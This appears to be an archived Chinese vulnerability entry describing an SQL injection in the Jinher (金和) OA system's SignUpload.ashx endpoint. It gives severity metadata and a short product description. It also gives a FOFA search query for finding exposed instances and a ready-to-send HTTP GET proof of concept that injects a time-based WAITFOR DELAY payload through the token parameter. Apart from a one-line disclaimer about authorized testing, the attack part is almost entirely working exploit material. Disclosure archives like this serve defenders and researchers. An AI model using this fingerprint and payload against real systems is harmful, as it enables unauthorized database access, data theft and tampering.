---
title: 金和OA系统接口SignUpload.ashx存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2024-09-26'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8261.html
biupoc_url: https://poc.biu.life/ti/iskIUCUeFX_B_RLbDX_QkBQ54IiELj4cVRV1Qyg_7VbYprlF85rtftin7PzsI6GYVGGnujL2sVWvQtxsBF_SavLwu_WmemAQ_de3Cx42UATtJlk
references: []
---

# 金和OA系统接口SignUpload.ashx存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iskIUCUeFX_B_RLbDX_QkBQ54IiELj4cVRV1Qyg_7VbYprlF85rtftin7PzsI6GYVGGnujL2sVWvQtxsBF_SavLwu_WmemAQ_de3Cx42UATtJlk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2024-09-26
- **PoC 状态**：Public

## 描述

金和OA是一款集协同办公管理、人力资源管理、项目管理、客户关系管理、企业目标管理、费用管理等多个业务范围于一体的管理平台。金和OA系统接口SignUpload.ashx存在SQL注入漏洞，允许攻击者通过恶意构造的SQL语句操控数据库，从而导致数据泄露、篡改或破坏，严重威胁系统安全。

## PoC

```http
# 金和OA系统接口SignUpload.ashx存在SQL注入漏洞



金和OA系统接口SignUpload.ashx存在SQL注入漏洞，允许攻击者通过恶意构造的SQL语句操控数据库，从而导致数据泄露、篡改或破坏，严重威胁系统安全。



## fofa



```javascript

body="JHSoft.Web.AddMenu" || app="金和网络-金和OA" || app="Jinher-OA"

```



## poc



```java

GET /C6/Jhsoft.Web.ask/SignUpload.ashx?token=1%3BWAITFOR+DELAY+%270%3A0%3A%201%27+--%20and%201=1_123_123&filename=1 HTTP/1.1

Host: ip:port 

User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.2117.157 Safari/537.36

Connection: close

Content-Length: 189

Content-Type: text/plain

Accept-Encoding: gzip

```



![image-20240920134727109](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202409201347183.png)
```

独立文件：[`pocs/2024/2024_金和oa系统接口signupload-ashx存在sql注入漏洞.http`](../../pocs/2024/2024_金和oa系统接口signupload-ashx存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8261.html
- 无
